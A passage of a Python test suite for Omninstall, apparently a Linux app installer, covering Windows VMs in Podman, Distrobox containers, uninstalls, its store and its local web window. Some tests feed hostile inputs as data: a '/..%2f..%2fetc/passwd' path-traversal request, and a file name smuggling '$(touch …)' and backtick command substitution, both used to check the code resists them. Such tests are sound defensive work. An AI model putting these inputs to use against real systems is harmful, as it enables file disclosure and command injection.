        self.assertIn("40 GB", windows.vm_why()["es"])
        self.assertTrue(windows.vm_new())
        store.mkdir(parents=True)
        self.assertIsNone(windows.vm_why())
        self.assertIn("40 GB", windows.vm_why(name="otro")["es"])

    def test_el_windows_de_verdad_se_enciende_al_abrirlo(self):
        import windows
        fake, log = self.d / "bin", self.d / "log"
        fake.mkdir()
        for name, body in (("podman", f'echo "$*" >> {log}; case $1 in exec) [ $(grep -c exec {log}) -ge 3 ];; esac'), ("xdg-open", f'echo "abre $*" >> {log}'), ("sleep", ":")):
            (fake / name).write_text(f"#!/bin/sh\n{body}\n")
            (fake / name).chmod(0o755)
        opened = []
        with unittest.mock.patch.object(windows, "which", lambda *n: str(fake / n[0])), unittest.mock.patch.object(windows, "launch", opened.append), \
                unittest.mock.patch.object(windows, "vm_state", lambda n=None: "running"), unittest.mock.patch.object(windows, "vm_port", lambda *a: 8010):
            steps = windows.vm_steps({"name": "x", "file": "x", "path": "/x"})
            for step in steps[-2:]:
                step.fn(Runs())
        e = core.Registry.all()["vm.windows"]
        self.addCleanup(core.Registry.drop, "vm.windows")
        self.assertEqual(opened, [e["launch"]])
        self.assertRegex(e["launch"][-1], r"^http://127\.0\.0\.1:8010/$")                 # where vm_port looks for it
        subprocess.run(e["launch"], env={**os.environ, "PATH": f"{fake}:{os.environ['PATH']}"}, check=True, timeout=20)
        ran = log.read_text().splitlines()
        self.assertEqual([ran[0], ran[-1], len(ran)], ["start omninstall-windows", "abre http://127.0.0.1:8010/", 5])   # on, answering (third try), open
        line = next(x for x in Path(e["paths"][0]).read_text().splitlines() if x.startswith("Exec="))
        self.assertIn("omninstall-windows", line)

    def test_el_windows_de_verdad_en_tu_idioma(self):
        import windows
        for lang, want in {"es_CO.UTF-8": "es-mx", "es_ES.UTF-8": "es", "pt_BR.UTF-8": "pt-br", "en_US.UTF-8": "en-us", "de_DE@euro": "de-de", "C.UTF-8": "en", "": "en",
                           "ast_ES.UTF-8": "en", "ca_ES.UTF-8": "en", "vi_VN": "en"}.items():   # not in its list: «ca» would be the French of Canada
            self.assertEqual(windows.vm_lang(lang), want, lang)

    def test_quitar_la_maquina_virtual_entera(self):
        import windows
        share, store_ = core.HOME / "Omninstall-Windows", core.DATA / "omninstall-windows"
        e = {"id": "vm.windows", "name": "Windows (Omninstall)", "kind": "vm", "container": "omninstall-windows", "store": str(store_), "share": str(share), "image": "dockurr/windows"}
        for d in (share, store_):
            d.mkdir(parents=True, exist_ok=True)
        (share / "factura.pdf").write_text("mía")
        names = [{"omninstall-windows"}, {"omninstall-windows"}]
        set_registry({e["id"]: e})
        v = uninstaller.preview("omninstall:" + e["id"])          # its documents inside go for good: said, and nothing is done without a «yes»
        self.assertTrue(v["confirm"] and v["warn"] == v["lost"] and str(share) in v["warn"]["es"] and "para siempre" in v["warn"]["es"])
        with self.assertRaises(core.OmninstallError) as no:
            uninstaller.run(v["token"], [], False, False)
        self.assertEqual(no.exception.text, v["lost"])
        with contextlib.redirect_stdout(io.StringIO()) as said, self.assertRaises(core.OmninstallError):
            load_cli().cmd_remove([e["id"]])
        self.assertIn(str(share), said.getvalue())
        self.assertEqual(windows.vm_share({"name": "Windows (Omnis)"}), core.HOME / "Omnis-Windows")   # one of before 2.0
        with unittest.mock.patch.object(windows, "containers", lambda: names.pop(0) if names else set()), \
                unittest.mock.patch.object(windows, "which", lambda *n: "podman"), unittest.mock.patch.object(windows, "has_image", lambda i: True):
            set_registry({e["id"]: e})
            with self.assertRaises(core.OmninstallError):        # it is still there after «rm»: said, and it stays in the list
                windows.uninstall(e)[0].fn(Runs())
            self.assertIn(e["id"], core.Registry.all())
            self.assertTrue(share.is_dir() and store_.is_dir())
            names[:] = [{"omninstall-windows"}, set()]
            ctx = Runs()
            windows.uninstall(e)[0].fn(ctx)
        self.assertEqual([a[1:] for a in ctx.ran], [["rm", "-f", "omninstall-windows"], ["rmi", "dockurr/windows"]])
        self.assertFalse(share.exists() or store_.exists())
        self.assertEqual((core.HOME / ".local/share/Trash/files/Omninstall-Windows/factura.pdf").read_text(), "mía")   # its documents can come back
        self.assertNotIn(e["id"], core.Registry.all())

    def test_podman_se_va_con_el_ultimo_contenedor(self):
        """The real Windows left Podman and 14 packages more behind, without a word."""
        import windows
        have = {"vim"}
        ready = linux.noted(core.Step(core.T("x", "x"), root=[["apt-get", "install", "-y", "podman"]]))

        class Apt(Runs):
            def run(self, argv, **kw):
                super().run(argv, **kw)
                (have.update if " install " in argv[-1] else have.difference_update)({"podman", "crun"})
        store_ = linux.SHARE / "containers/storage"
        said = {"ps": "", "images": "", "volume": ""}
        with unittest.mock.patch.object(uninstaller, "installed_packages", lambda: set(have)), unittest.mock.patch.object(uninstaller, "simulate", lambda p: (p, True)), \
                unittest.mock.patch.object(linux, "which", lambda *n: "/usr/bin/podman" if "podman" in have else None), \
                unittest.mock.patch.object(linux, "out", lambda a, *k, **kw: said[a[1]]):
            self.addCleanup(linux.TOOLS.unlink, missing_ok=True)
            set_registry({"vm.windows": {"id": "vm.windows", "name": "W", "kind": "vm"}})
            ready.fn(Apt())
            self.assertEqual(linux.brought(file=linux.TOOLS), {"podman", "crun"})     # never «vim», which was there before
            store_.mkdir(parents=True, exist_ok=True)
            ctx = Apt()
            linux.drop_container_tools(ctx)             # an app still needs it
            set_registry({})
            for k in said:                              # a container, an image or a volume of yours; «?» is that it did not answer
                said[k] = "?"
                linux.drop_container_tools(ctx)
                said[k] = ""
            self.assertEqual(ctx.ran, [])
            no = Runs(**{c: 126 for c in ("pkexec", "sudo", "doas", "sh")})
            with self.assertRaises(core.OmninstallError):
                linux.drop_container_tools(no)          # without your password it stays, it says so and it is still noted
            self.assertIn("Podman", no.notes[0]["es"])
            self.assertEqual(linux.brought(file=linux.TOOLS), {"podman", "crun"})
            linux.drop_container_tools(ctx)
            self.assertEqual((len(ctx.ran), ctx.ran[0][-2:]), (2, ["system", "migrate"]))   # its waiting process ends first
            self.assertRegex(ctx.ran[1][-1], r"var/lib/containers.* && .*\bcrun podman$")
        self.assertEqual((have, linux.brought(file=linux.TOOLS), store_.exists()), ({"vim"}, set(), False))
        steps = lambda kind: [s for s in self.steps_to_remove(kind) if "contenedores" in s.title["es"]]
        linux.brought({"podman"}, linux.TOOLS)
        self.assertEqual([len(steps(k)) for k in ("vm", "box", "web")], [1, 1, 0])
        self.assertTrue(steps("vm")[0].optional)        # the app is gone already: this may not turn it into a failure

    @staticmethod
    def steps_to_remove(kind):
        it = {"group": "omninstall", "kind": kind, "id": "omninstall:x", "name": "x"}
        uninstaller.PREVIEWS["t"] = {"at": time.time(), "item": it, "removes": [], "extra": [], "blocked": None, "left": {}}
        with unittest.mock.patch.object(uninstaller, "uninstall_steps", lambda *a: []):
            return uninstaller.run("t", [])[1]

    def test_root_unused(self):
        """What root checks before removing Podman: containers or images made with sudo."""
        d = self.d / "storage"
        cmd = [*linux.ROOT_UNUSED[:2], linux.ROOT_UNUSED[2].replace("/var/lib/containers/storage", str(d))]
        self.assertEqual(subprocess.run(cmd).returncode, 0)      # nobody used it as root
        (d / "overlay-images").mkdir(parents=True)
        (d / "overlay-images/images.json").write_text("[]")
        self.assertEqual(subprocess.run(cmd).returncode, 0)
        (d / "overlay-images/images.json").write_text('[{"id":"abc"}]')
        self.assertEqual(subprocess.run(cmd).returncode, 1)

    # --- removals that failed without saying so
    def test_flatpak_que_no_se_deja_quitar(self):
        e = {"id": "flatpak.a.b.C", "name": "C", "kind": "flatpak", "ref": "a.b.C"}
        first = linux.uninstall(e)[0]
        with unittest.mock.patch.object(linux, "which", lambda *n: "/usr/bin/flatpak"):
            with unittest.mock.patch.object(linux.subprocess, "run", exits(0)), self.assertRaises(core.OmninstallError):
                first.fn(Runs(flatpak=1))
            with unittest.mock.patch.object(linux.subprocess, "run", exits(1)):   # someone already removed it: carry on
                ctx = Runs(flatpak=1)
                first.fn(ctx)
                self.assertEqual(ctx.ran, [])
        self.assertFalse(first.optional)

    def test_contenedor_se_va_con_la_ultima_app(self):
        import windows
        a, b = ({"id": f"omninstall-arch.{x}", "name": x, "kind": "box", "box": "omninstall-arch", "pkg": x, "image": "img"} for x in "ab")
        with unittest.mock.patch.object(windows, "containers", lambda: {"omninstall-arch"}), unittest.mock.patch.object(windows, "drop_container") as drop:
            set_registry({a["id"]: a, b["id"]: b})
            with self.assertRaises(core.OmninstallError):
                linux.uninstall(a)[0].fn(Runs(distrobox=1))
            linux.uninstall(a)[0].fn(Runs())
            drop.assert_not_called()                       # «b» lives there
            set_registry({a["id"]: a})
            linux.uninstall(a)[0].fn(Runs())
            self.assertEqual(drop.call_args[0][1:], ("omninstall-arch", "img"))
        with unittest.mock.patch.object(windows, "containers", lambda: set()):   # it is gone: «distrobox enter» would make it again
            ctx = Runs()
            linux.uninstall(a)[0].fn(ctx)
            self.assertEqual(ctx.ran, [])

    def test_el_contenedor_arranca_con_el_distrobox_de_mint(self):
        """Distrobox 1.7 pasa como contraseña cifrada algo que no lo es: las imágenes nuevas (Fedora, Arch) lo rechazan y sin esto no llegaban a arrancar."""
        for kind in linux.BOXES:
            steps = linux.box_steps({"kind": kind, "name": "x", "path": "/tmp/x", "version": "", "extra": {}})
            argv = next(s.argv for s in steps if s.argv and s.argv[:2] == ["distrobox", "create"])
            self.assertEqual(argv, linux.new_box(*linux.BOXES[kind][:2]))   # lo que se enseña es lo que se ejecuta
        hook = argv[argv.index("--pre-init-hooks") + 1]
        self.assertFalse(set(hook) & set('"$`\\*?['))   # distrobox lo mete entre comillas dobles en un «eval», y lo lee otro sin comillas
        d = Path(tempfile.mkdtemp())
        try:
            fake = d / "chpasswd"
            fake.write_text(f"#!/bin/sh\nread -r line\ncase $line in *:?*) echo invalid password hash >&2; exit 1;; esac\necho \"$1 $line\" >> {d}/done\n")
            fake.chmod(0o755)
            (d / "init").write_text('set -o errexit\nif [ -n "$1" ]; then hook=$1; eval ${hook}; fi\nprintf "%s:%s" me 0123abcd | chpasswd -e\nprintf "%s:" me | chpasswd -e\necho started\n')
            for with_it in ("", hook):
                r = subprocess.run(["sh", "-c", f'sh {d}/init "{with_it}"'], env={"PATH": f"{d}:/usr/bin:/bin"}, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, check=False)
                self.assertEqual(r.stdout.strip(), b"started" if with_it else b"")
            self.assertEqual((d / "done").read_text(), "-e me:\n")   # y la segunda, que la vacía, sí se aplica
        finally:
            shutil.rmtree(d)

    def test_la_orden_llega_entera_al_contenedor(self):
        """Distrobox 1.7 evalúa la orden fuera, entre comillas dobles; el 1.8 y los siguientes la pasan tal cual. Con los dos llega lo mismo, y nada del nombre se ejecuta."""
        d = Path(tempfile.mkdtemp())
        old = ("container_command=$1; shift; for arg in \"$@\"; do arg=\"$(echo \"${arg}x\" | sed 's|'\\''|'\\'\\\\\\\\\\'\\''|g')\"; arg=\"${arg%x}\"; "
               "container_command=\"${container_command} '${arg}'\"; done\neval \"/bin/sh -c \\\"${container_command}\\\"\"\n")
        try:
            for how in (old, '"$@"\n'):
                (d / "distrobox").write_text("#!/bin/sh\nset -o nounset\nshift 3\n" + how)
                (d / "distrobox").chmod(0o755)
                with unittest.mock.patch.dict(os.environ, {"PATH": f"{d}:{os.environ['PATH']}"}):
                    job = core.Job(core.T("x", "x"), [])
                    args = f"/tmp/it's $(touch {d}/bad) `touch {d}/bad` \"x\".rpm", "pkg"
                    self.assertEqual(linux.run_in_box(job, "b", 'cat; for d in 1 "$2"; do echo "<$d>"; done; echo "$1"; ! true', *args, ok=(1,)), 1)
                    self.assertEqual(list(job.lines)[-3:], ["<1>", "<pkg>", args[0]])
                    self.assertIn("for d in 1", job.lines[0])   # el registro dice lo que se hace, no las letras
                self.assertFalse((d / "bad").exists())
        finally:
            shutil.rmtree(d)

    def test_su_acceso_sale_al_menu_con_cualquier_distrobox(self):
        """El 1.8 acepta la ruta del acceso directo; el 1.7 (Mint 22) solo busca por nombre, y donde no es: se le enseña una carpeta con ese y nada más."""
        d = Path(tempfile.mkdtemp())
        try:
            (d / "distrobox-export").write_text(
                '#!/bin/sh\nif [ -e "$2" ]; then [ "$NEW" ] || exit 127; echo "$2" $3; exit; fi\n'
                'ls -d "$XDG_DATA_HOME/applications" 2>/dev/null; cd "$XDG_DATA_DIRS/applications" && echo "$2" "$(grep -l "Exec=.*$2.*" *)" $3\n')
            (d / "distrobox-export").chmod(0o755)
            for line, key in (("yazi %f", "yazi"), ("env A=1 B=2 /opt/x/app --new", "app"), ('"/opt/My App/run" %U', "My")):
                (d / "one.desktop").write_text(f"[Desktop Entry]\nName=One\nExec={line}\n[Desktop Action a]\nExec=other\n")
                for more in ([], ["--delete"]):
                    for new, want in (("1", [str(d / "one.desktop"), *more]), ("", [key, "one.desktop", *more])):
                        r = subprocess.run(["sh", "-c", linux.BOX_APP + 'app "$@"', "x", str(d / "one.desktop"), *more], env={"PATH": f"{d}:/usr/bin:/bin", "NEW": new, "TMPDIR": str(d)},
                                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT, check=True)
                        self.assertEqual(r.stdout.decode().split(), want)
            self.assertEqual(sorted(p.name for p in d.iterdir()), ["distrobox-export", "one.desktop"])   # no queda nada temporal
        finally:
            shutil.rmtree(d)
        install = linux.box_steps({"kind": "rpm", "name": "x", "path": "/tmp/x", "version": "", "extra": {}})
        self.assertTrue(any('mkdir -p "$HOME/.local/bin"' in " ".join(s.argv or []) for s in install))   # en un PC recién estrenado no existe

    def test_el_error_sin_los_colores_de_la_terminal(self):
        job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), ["sh", "-c", r"printf 'no space left\n\033[0m\033[31m'; exit 3"])])
        self.assertFalse(job.execute())
        self.assertEqual(job.error["en"], "The step ended with error 3. no space left")
        self.assertNotIn("\x1b", "".join(job.lines))

    def test_docker_parado_no_es_que_no_haya_nada(self):
        import windows
        with unittest.mock.patch.object(windows, "which", lambda *n: "docker"), unittest.mock.patch.object(windows.subprocess, "run", exits(1)), self.assertRaises(core.OmninstallError):
            windows.containers()

    def test_flatpak_suelto_dice_que_app_es(self):
        f = self.d / "descarga (3).flatpak"
        f.write_bytes(b"flatpak\0\1\0\x89\xe5" + b"\0" * 300 + b"ref\0app/org.ejemplo.Mi_App/x86_64/stable\0" + b"\0" * 50)
        c = inspector.inspect(str(f))
        self.assertEqual((c["kind"], c["extra"]["Name"], c["extra"]["Branch"], c["arch"]), ("flatpak", "org.ejemplo.Mi_App", "stable", "x86_64"))
        r = next(r for r in linux.routes(c) if r.id == "flatpak")
        with unittest.mock.patch.object(linux, "need", lambda *a, **k: []):
            r.build({})[-1].fn(Ctx())
        self.assertEqual(core.Registry.all()["flatpak.org.ejemplo.Mi_App"]["ref"], "org.ejemplo.Mi_App")

    # --- the store
    def test_dos_programas_del_mismo_nombre(self):
        """Choosing the second one installed the first: both routes had the same id."""
        with unittest.mock.patch.object(store.windows, "why_no_wine", lambda: None):
            rs = store.routes_for(["winget:Uno.App", "winget:Otro.App", "flatpak:a.b.C", "flatpak:d.e.F"], "App")
        self.assertEqual(len({r.id for r in rs}), 4)
        self.assertEqual({r.id: r.title["es"].split(" · ")[1] for r in rs if r.id.startswith("winget")}, {"winget": "Uno.App", "winget-2": "Otro.App"})

    def test_una_tienda_lenta_no_para_la_busqueda(self):
        go = threading.Event()
        self.addCleanup(go.set)
        real = store.wait
        with unittest.mock.patch.dict(store.SOURCES, {"native": lambda q: [{"name": "Hola", "summary": core.T("", ""), "refs": ["native:hola"], "source": "apt"}],
                                                      "flathub": lambda q: go.wait(30) and []}), unittest.mock.patch.object(store, "wait", lambda f, timeout: real(f, timeout=0.3)):
            t = time.monotonic()
            r = store.search("hola", ["native", "flathub"])
        self.assertLess(time.monotonic() - t, 5)
        self.assertIn("Hola", [x["name"] for x in r["results"]])
        self.assertEqual([(e["source"], e["error"]["es"]) for e in r["errors"]], [("flathub", "Tarda demasiado en contestar.")])

    def test_al_dia_distingue_las_de_32_bits(self):
        rows = "Listing...\nlibx3/noble-updates 0.8-5 amd64 [upgradable from: 0.8-4]\nlibx3/noble-updates 0.8-5 i386 [upgradable from: 0.8-4]\ntzdata/noble 2 all [upgradable from: 1]\n"
        apt = system.PM("apt") if hasattr(system, "PM") else type(system.pm())("apt")
        with unittest.mock.patch.object(system, "out", lambda argv, *a, **k: "amd64\n" if argv[0] == "dpkg" else rows):
            self.assertEqual(apt.updates(), ["libx3", "libx3:i386", "tzdata"])

    # --- the window and its server
    def test_direcciones_imposibles(self):
        srv = server.make_server(0)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        for path in ("/%00", "/" + "a" * 5000, "/..%2f..%2fetc/passwd"):
            c = http.client.HTTPConnection("127.0.0.1", srv.server_port, timeout=10)
            c.request("GET", path)
            self.assertEqual(c.getresponse().status, 404, path[:20])
            c.close()

    def test_doble_clic_un_solo_trabajo(self):
        go = threading.Event()
        self.addCleanup(go.set)
        make = lambda: core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: go.wait(20))])
        a, b, c = (server.enqueue(k, make)["id"] for k in ("k1", "k1", "k2"))
        self.assertEqual(a, b)
        self.assertNotEqual(a, c)
        go.set()
        end = time.monotonic() + 20
        while core.QUEUE.busy() and time.monotonic() < end:
            time.sleep(0.05)
        self.assertNotEqual(server.enqueue("k1", make)["id"], a)   # it ended: asking again does it again

    def test_tras_actualizar_no_queda_el_servidor_viejo(self):
        """The server outlives its window: opened again with newer code, the old one leaves (never in the middle of a job)."""
        cli, run = load_cli(), server.RUN / "server.json"
        with unittest.mock.patch.dict(os.environ, {"OMNINSTALL_PORT": "52700"}):
            first = cli.ensure_server()
            self.addCleanup(lambda: cli.stop_server(json.loads(run.read_text())))
            self.assertEqual(cli.ensure_server()["pid"], first["pid"])   # the same code: the same server
            run.write_text(json.dumps({**first, "code": "older"}))
            with unittest.mock.patch.object(cli, "api", lambda *a, **k: {"ok": True, "busy": True}):
                self.assertEqual(cli.ensure_server()["pid"], first["pid"])   # it is installing something: not touched
            second = cli.ensure_server()
            self.assertNotEqual(second["pid"], first["pid"])
            self.assertEqual(second["code"], server.CODE)
            with self.assertRaises(OSError):
                cli.api(first, "GET", "/api/ping", timeout=2)   # the old one no longer answers

    def test_espera_al_servidor_en_un_pc_lento(self):
        cli, run, now = load_cli(), server.RUN / "server.json", [0.0]
        run.parent.mkdir(parents=True, exist_ok=True)
        run.unlink(missing_ok=True)
        self.addCleanup(run.unlink, missing_ok=True)
        dead = []

        def sleep(s):
            now[0] += s
            if now[0] > 30 and not dead:
                run.write_text('{"pid": 1}')
        for where, name, new in ((cli.time, "sleep", sleep), (cli.time, "monotonic", lambda: now[0]), (cli, "api", lambda *a, **k: {"ok": True}),
                                 (cli.subprocess, "Popen", lambda *a, **k: unittest.mock.Mock(poll=lambda: 1 if dead else None))):
            p = unittest.mock.patch.object(where, name, new)
            p.start()
            self.addCleanup(p.stop)
        self.assertEqual(cli.ensure_server(), {"pid": 1})   # 30 seconds: slow, not broken
        run.unlink()
        dead.append(1)
        now[0] = 0
        with self.assertRaises(cli.OmninstallError) as e:   # main() says it in the language of the user
            cli.ensure_server()
        self.assertIn("does not start", e.exception.text["en"])
        self.assertLess(now[0], 5)                          # it died: said at once

    def test_ventana_guarda_lo_suyo_en_omninstall(self):
        src = (ROOT / "backend/window.py").read_text()
        self.assertIn('base_data_directory=str(DATA / "window"), base_cache_directory=str(CACHE / "window")', src)
        self.assertIn("web-process-terminated", src)


# The donation window opens by itself a moment after the start: on a slow PC, that is in the middle of a test and on top of what it looks at.
HUSH = "(window.showDonate = () => 0, $('donate').close(), 1)"


class TestInterfaz(unittest.TestCase):
    """The interface in the real engine of the window, off screen (skipped without WebKitGTK or without a screen)."""
    VIEWS = ("home", "store", "apps", "remove", "updates", "drivers", "clean", "diagnose", "guide")

    @classmethod
    def setUpClass(cls):
        if not (os.environ.get("DISPLAY") or os.environ.get("WAYLAND_DISPLAY")):
            raise unittest.SkipTest("no screen")
        cls.env = unittest.mock.patch.dict(os.environ, {"XDG_RUNTIME_DIR": RUNTIME} if RUNTIME else {})   # the engine needs the real one
        cls.env.start()
        cls.addClassCleanup(cls.env.stop)
        try:
            import ui_real
        except (ImportError, ValueError) as e:
            raise unittest.SkipTest(f"no WebKitGTK: {e}") from None
        cls.R = ui_real
        cls.srv = server.make_server(0)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.addClassCleanup(cls.srv.server_close)
        cls.addClassCleanup(cls.srv.shutdown)

    def url(self):
        return f"http://127.0.0.1:{self.srv.server_port}/#k=" + server.api_ticket(None, {})["ticket"]

    def ready(self, ui):
        self.addCleanup(ui.close)
        if not ui.wait("document.querySelectorAll('#home-picks .card').length", 40):
            self.fail("the page is empty: " + ui.seen())
        return ui

    def speak(self, ui, lang):
        """Choose a language as a person does: in the list at the top."""
        ui.js(f"($('lang').value = '{lang}', $('lang').dispatchEvent(new Event('change')), 1)")
        self.assertTrue(ui.wait(f"LANG === '{lang}' && document.documentElement.lang === '{lang}'", 5), lang)

    def test_lo_lento_no_atasca_los_botones(self):
        """The browser opens six connections: with every slow reading stuck, the language and the buttons still answer at once."""
        go, live, most, twice, real = threading.Event(), [], [0], [], server.Handler.route
        slow = re.compile(r"[?&]wait=1|^/api/(search|catalog|inventory|updates|clean|drivers)\b")

        def route(handler, method):
            path = handler.path
            if method == "GET" and slow.search(path):
                twice.extend([path] if path in live else [])
                live.append(path)
                most[0] = max(most[0], len(live))
                go.wait(60)
                live.remove(path)
            return real(handler, method)
        self.addCleanup(go.set)
        with unittest.mock.patch.object(server.Handler, "route", route):
            ui = self.ready(self.R.UI(self.url(), (900, 700)))
            ui.js(HUSH)
            for view in self.VIEWS * 3:
                ui.js(f"go('{view}')")
                ui.sleep(0.1)
            for word in ("uno", "dos", "tres"):
                ui.js(f"(search('{word}'), 1)")
                ui.sleep(0.1)
            self.speak(ui, "de")
            ui.js("(ask('GET', '/api/ping').then(() => { window.pong = 1; }), 1)")
            self.assertTrue(ui.wait("window.pong === 1", 5), ui.seen())
            self.assertLessEqual(most[0], 4)
            self.assertEqual(twice, [], "the same reading, asked twice at once")
            go.set()
            self.assertTrue(ui.wait("LINE.length === 0 && READING.size === 0", 90), ui.js("JSON.stringify([LINE.map((x) => x.path), [...READING]])"))
            self.assertFalse(ui.js("$('store-note').textContent.includes(t('apiDown'))"), "a search that was let go of must not look like a failure")

    def test_motivo_a_la_vista(self):
        """A file that could not be opened: the window says why, as plain text and without the donation window on top."""
        ui = self.ready(self.R.UI(self.url() + "&e=foto.deb%3A%20%3Cb%3Eno%3C%2Fb%3E", (900, 700)))
        self.assertTrue(ui.wait("document.body.innerText.includes('foto.deb: <b>no</b>')", 5))
        ui.sleep(1.5)
        self.assertFalse(ui.js("$('donate').open"))

    def test_aviso_legal_a_la_vista(self):
        """Whose app it is, in every view, and the legal notice one click away, in both languages."""
        ui = self.ready(self.R.UI(self.url(), (420, 700)))
        ui.js(HUSH)
        for v in self.VIEWS:
            ui.js(f"go('{v}')")
            self.assertTrue(ui.js("(() => { const r = document.querySelector('.foot').getBoundingClientRect(); return r.width > 0 && r.right <= innerWidth; })()"), v)
        self.assertEqual(ui.js("document.querySelector('.foot a').href"), "https://qhero.net/")
        seen = set()
        for lang in ("es", "en"):
            self.speak(ui, lang)
            ui.js("$('legal-btn').click()")
            self.assertTrue(ui.js("$('legal').open"))
            self.assertIn("qhero.net", ui.js("$('legal-by').textContent"))
            self.assertEqual(ui.js("$('legal-body').querySelectorAll('h3').length"), 6)
            seen.add((ui.js("LANG"), ui.js("$('legal-full').href").rsplit("/", 1)[-1]))
            ui.js("document.querySelector('#legal .close').click()")
            self.assertFalse(ui.js("$('legal').open"))
        self.assertEqual(seen, {("es", "LEGAL.es.md"), ("en", "LEGAL.md")})

    def test_boton_reportar_error(self):
        """«Report a bug» is at the top of every view and in the panel of a job that failed (only then), and says nothing about you in its link."""
        url = "https://qhero.net/contactanos/"
        ui = self.ready(self.R.UI(self.url(), (420, 700)))
        ui.js(HUSH)
        seen = set()
        for size in ((420, 700), (1240, 820)):
            ui.resize(*size)
            for v in self.VIEWS:
                ui.js(f"go('{v}')")
                self.assertTrue(ui.js("(() => { const r = $('report-btn').getBoundingClientRect(); return r.width > 20 && r.left >= 0 && r.right <= innerWidth && r.top >= 0; })()"), (v, size))
        for lang in ("es", "en"):
            self.speak(ui, lang)
            self.assertEqual(ui.js("[$('report-btn').href, $('report-btn').target, $('report-btn').rel]"), [url, "_blank", "noopener noreferrer"])
            seen.add(ui.js("$('report-btn').textContent.trim()"))
        self.assertEqual(seen, {"🐞 Reportar un error", "🐞 Report a bug"})
        for state, links in (("failed", [url]), ("cancelled", []), ("done", [])):
            ui.js(f"(showJobLike('x'), finish({{state: '{state}', error: {{es: 'a', en: 'b'}}}}), 1)")
            self.assertEqual(ui.js("[...document.querySelectorAll('#job-result a')].map((a) => a.href)"), links, state)
        self.assertEqual(ui.errors(), [])

    def test_drivers_en_la_ventana(self):
        """Every row and button of «Drivers»: a device without a driver showed «[object HTMLButtonElement]» where its «Install» button goes."""
        T, S = server.drivers.T, server.drivers.STATES
        def row(status, **more):
            return {"id": status, "name": status, "vendor": "Acme", "kind": "wifi", "type": T("Wi-Fi", "Wi-Fi"), "drivers": [], "options": [], "notes": [], "help": None, "status": status, "state": S[status], **more}
        def piece(i, status, new=""):
            return {"id": i, "name": T(i, i), "version": "1", "new": new, "packages": [i], "held": [], "devices": ["a"], "status": status, "notes": [T("nota", "note")], "state": S[status]}
        two = [{"package": "best-dkms", "best": True, "builtin": False}, {"package": "other-dkms", "best": False, "builtin": False}, {"package": "in-kernel", "best": False, "builtin": True}]
        drv = {"name": "wl", "from": "package", "version": "6", "package": "wl-dkms"}
        pc = {"ready": True, "devices": [row("missing", options=two, help="https://example.org/"), row("better", options=two, drivers=[drv]), row("ok", drivers=[{**drv, "from": "hand", "package": None}])],
              "pieces": [piece("kernel", "update", "2"), piece("nvidia", "blocked", "2")], "extra": [], "notes": [T("aviso", "warning")], "manager": "apt", "known": True, "whole": False, "notify": False,
              "firmware": [{"id": "f1", "name": "Dock", "vendor": "Acme", "version": "1", "new": "2", "about": "", "urgent": False, "mains": False, "status": "update", "state": S["update"]}],
              "system": {"kernel": "6", "next": None, "secure_boot": False, "checked": 1, "fresh": True},
              "summary": {"devices": 3, "working": 2, "missing": 1, "updates": 1, "better": 1, "blocked": 1, "restart": False}}
        with unittest.mock.patch.object(server.drivers, "look", lambda *a, **k: pc):
            ui = self.ready(self.R.UI(self.url(), (1240, 820)))
            ui.js(HUSH)
            self.speak(ui, "en")
            ui.js("go('drivers')")
            self.assertTrue(ui.wait("document.querySelectorAll('#v-drivers .drv').length === 6", 20))
        self.assertNotIn("[object", ui.js("$('v-drivers').textContent"))
        self.assertEqual(ui.js("$('drv-badge').textContent"), "3")
        ui.js("(window.sent = [], window.asked = [], window.confirm = (q) => asked.push(q), window.follow = () => 0, window.api = async (m, u, d) => (sent.push(d), {}), 1)")
        ui.js("(document.querySelectorAll('#v-drivers .drv button').forEach((b) => b.click()), 1)")
        ui.sleep(.5)
        self.assertEqual(sorted(json.dumps(d, sort_keys=True) for d in ui.js("sent")), sorted(json.dumps(d, sort_keys=True) for d in (
            {"action": "install", "device": "missing", "package": "best-dkms", "confirmed": True}, {"action": "install", "device": "missing", "package": "other-dkms", "confirmed": True},
            {"action": "install", "device": "better", "package": "best-dkms", "confirmed": True}, {"action": "update", "ids": ["kernel"], "confirmed": True}, {"action": "firmware", "ids": ["f1"], "confirmed": True})))
        self.assertEqual(ui.js("asked.length"), 5)
        self.assertEqual(ui.errors(), [])

    def test_ejecutar_y_windows_de_verdad_en_la_ventana(self):
        """What needs no installation says «Run», and a Windows file that failed always leaves a way on: a button, or what this PC lacks."""
        ui = self.ready(self.R.UI(self.url(), (1000, 760)))
        ui.js(HUSH)
        self.speak(ui, "es")
        way = {"title": {"es": "a", "en": "a"}, "note": {"es": "b", "en": "b"}, "why": None, "commands": []}
        s = {"id": "s1", "name": "x.exe", "ready": True, "routes": [{**way, "id": "wine", "level": "best", "run": True}, {**way, "id": "vm", "level": "good", "run": False}]}
        ui.js("(window.sent = [], window.asked = [], window.yes = false, window.confirm = (q) => (asked.push(q), yes), window.follow = () => 0, window.api = async (m, u, d) => (sent.push(d), {}), 1)")
        ui.js(f"(showSubject({json.dumps(s)}, null), 1)")
        self.assertEqual(ui.js("[...document.querySelectorAll('.route .btn')].map((b) => b.textContent)"), ["Ejecutar", "Instalar"])
        ui.js("(document.querySelector('.route .btn').click(), 1)")
        ui.sleep(.3)
        self.assertEqual(ui.js("sent"), [{"subject": "s1", "route": "wine", "confirmed": False}])

        def end(state, **alt):
            ui.js("(sent.length = asked.length = 0, 1)")
            job = {"state": state, "error": {"es": "motivo", "en": "reason"}, "result": {"message": {"es": "bien", "en": "good"}}, "alt": {"subject": "s2", "route": "vm", "why": None, "danger": False, "new": True, **alt}}
            ui.js(f"(showJobLike('x'), finish({json.dumps(job)}), 1)")
            return ui.js("[...document.querySelectorAll('#job-result button')].map((b) => b.textContent)")

        click = "(document.querySelector('#job-result button').click(), 1)"
        self.assertEqual(end("failed"), ["Abrirlo en Windows de verdad"])
        ui.js(click)
        ui.sleep(.3)
        self.assertEqual([ui.js("sent"), ui.js("asked.length")], [[], 1])   # 40 GB: never without a yes
        ui.js("yes = true, 1")
        ui.js(click)
        ui.sleep(.3)
        self.assertEqual(ui.js("sent"), [{"subject": "s2", "route": "vm", "confirmed": False}])
        self.assertEqual(end("failed", new=False), ["Abrirlo en Windows de verdad"])   # that Windows is already there: it does not ask again
        ui.js(click)
